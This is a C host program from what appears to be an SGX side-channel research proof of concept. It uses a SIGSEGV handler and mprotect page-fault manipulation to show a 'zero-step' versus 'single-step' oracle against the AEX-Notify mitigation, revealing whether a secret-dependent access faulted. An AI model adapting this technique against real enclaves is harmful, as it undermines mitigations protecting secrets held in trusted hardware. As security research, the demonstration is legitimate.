#include <sched.h>
#include <stdio.h>
#include <signal.h>
#include <sgx_urts.h>
#include <sys/mman.h>
#include "Enclave/encl_u.h"

/*
 * Optionally include libsgxstep for improved debug output (intra-enclave RIP).
 *
 * NOTE: include dummy implementations for patched SDK dependencies here so we
 * don't have to patch and recompile the URTS from the SDK.
 */
#ifdef SGX_STEP
    #include "enclave.h"
    
    void* sgx_get_aep(void)
    {
        return NULL;
    }
    
    void sgx_set_aep(void* aep)
    {
    }
    
    extern struct sgx_step_enclave_info victim;
    void* sgx_get_tcs(void)
    {
        /* hard-code expected TCS address to to avoid having to patch custom SDK */
        return (void*) (victim.base + 0x202000);
    }
#endif

#define ASSERT(cond)                                                         \
    do {                                                                     \
        if (!(cond))                                                         \
        {                                                                    \
            perror("[" __FILE__ "] assertion '" #cond "' failed");           \
            abort();                                                         \
        }                                                                    \
    } while(0)

#define SGX_ASSERT(f)  do {                                                  \
    if ( 0 != (sgx_rv = (f)) )                                               \
    {                                                                        \
       printf( "Error calling enclave at %s:%d (rv=0x%x)\n", __FILE__,       \
                                              __LINE__, sgx_rv);             \
       abort();                                                              \
    }} while(0)


#define MPROTECT(addr, prot)                                                 \
    do {                                                                     \
        void *page_addr = (void*) ((uint64_t) addr & ~0xfff);                \
        printf("    L mprotect: %s access to page %p..\n", (prot) == PROT_NONE ? \
                "revoking" : "restoring", page_addr);                        \
        ASSERT( addr != NULL && mprotect(page_addr, 0x1000, prot) == 0 );    \
    } while(0)

sgx_enclave_id_t eid = 0;
void *target_addr = NULL, *code_addr = NULL, *ctd_addr = NULL;
int sgx_rv = 0;
int g_fault_cnt = 0;
int g_zero_step = 1;

void ocall_print_string(const char *str, uint64_t arg1)
{
    printf("      L [enclave] ");
    printf(str, arg1);
}

void fault_handler(int signo, siginfo_t * si, void  *ctx)
{
    switch ( signo )
    {
        case SIGSEGV:
            printf("  +++ AEX: ");
            #ifdef SGX_STEP
                printf("@%#07x ", edbgrd_erip()-(uint64_t)get_enclave_base());
            #endif
            if (++g_fault_cnt == 1)
            {
                /*
                 * NOTE: we "simulate" a zero vs. multi-/single-step here by
                 * assigning permissions or not, such that the next AEX (fault)
                 * happens either inside the atomic stub (PROT_NONE) or the
                 * next application instruction (PROT_WRITE).
                 */
                if (!g_zero_step)
                {
                    printf("simulating single-step (next AEX in enclave application)\n");
                    MPROTECT(target_addr, PROT_READ);
                }
                else
                {
                    printf("simulating zero-step (next AEX in atomic mitigation stub)\n");
                }
            }
            else if (g_fault_cnt == 2)
            {
                printf("re-entering %s-stepped enclave via AEX-Notify handler\n",
                        g_zero_step ? "zero" : "single");
                MPROTECT( ctd_addr , PROT_NONE );
            }
            else if (g_fault_cnt == 3)
            {
                printf("page-fault state machine: entering ct_decode\n");
                MPROTECT( ctd_addr , PROT_READ | PROT_EXEC );
                MPROTECT( ctd_addr+0x1000, PROT_NONE );
                MPROTECT( code_addr, PROT_NONE );
            }
            else if (g_fault_cnt == 4)
            {
                printf("page-fault state machine: inside ct_decode\n");
                if (si->si_addr == code_addr)
                    printf("        L this was a single-step: secret-dependent CTD *RIP access faulted\n");
                else
                    printf("        L this was a zero-step: secret-dependent CTD *RIP access did not fault\n");

                MPROTECT( ctd_addr+0x1000, PROT_READ | PROT_EXEC );
                MPROTECT( target_addr, PROT_READ | PROT_WRITE );
                MPROTECT( code_addr, PROT_READ | PROT_EXEC );
            }
            break;

        default:
            printf(".. caught unknown signal '%d'\n", signo);
            abort();
    }
}

void register_fault_handler(void)
{
    struct sigaction act, old_act;
    memset(&act, sizeof(sigaction), 0);
    act.sa_sigaction = fault_handler;
    act.sa_flags = SA_RESTART | SA_SIGINFO;
    sigfillset(&act.sa_mask);

    ASSERT (!sigaction( SIGSEGV, &act, &old_act ));
}

int main( int argc, char **argv )
{
    sgx_launch_token_t token = {0};
    int updated = 0;

    puts("== creating enclave ==");
    SGX_ASSERT( sgx_create_enclave( "./Enclave/encl.so", /*debug=*/1,
                                &token, &updated, &eid, NULL ) );
    #if SGX_STEP
        printf("enclave base at %p\n", get_enclave_base());
    #endif

    SGX_ASSERT( get_target_addr(eid, &target_addr) );
    SGX_ASSERT( get_code_addr(eid, &code_addr) );
    SGX_ASSERT( get_ctd_addr(eid, &ctd_addr) );
    printf("target data page at %p; code page at %p; ctd at %p\n", target_addr, code_addr, ctd_addr);
    register_fault_handler();

    puts("\n== dry run to allocate pages ==");
    SGX_ASSERT( ecall_access_target_loc(eid) );

    /*
     * First trigger AEX-Notify through a simple page fault in the application;
     * this will bring us to the fault_handler above, where we will "simulate" a
     * zero-step vs. single-/multi-step interrupt by either faulting in or outside
     * the AEX-Notify atomic asm stub.
     */
    puts("\n== demonstrating zero-step oracle ==");
    MPROTECT( target_addr, PROT_NONE );
    printf("entering ecall_access_target_loc\n");
    SGX_ASSERT( ecall_access_target_loc(eid) );

    puts("\n== demonstrating single-step oracle ==");
    g_zero_step = 0;
    g_fault_cnt = 0;
    MPROTECT( target_addr, PROT_NONE );
    printf("entering ecall_access_target_loc\n");
    SGX_ASSERT( ecall_access_target_loc(eid) );

    puts("all is well; exiting..");
    return 0;
}
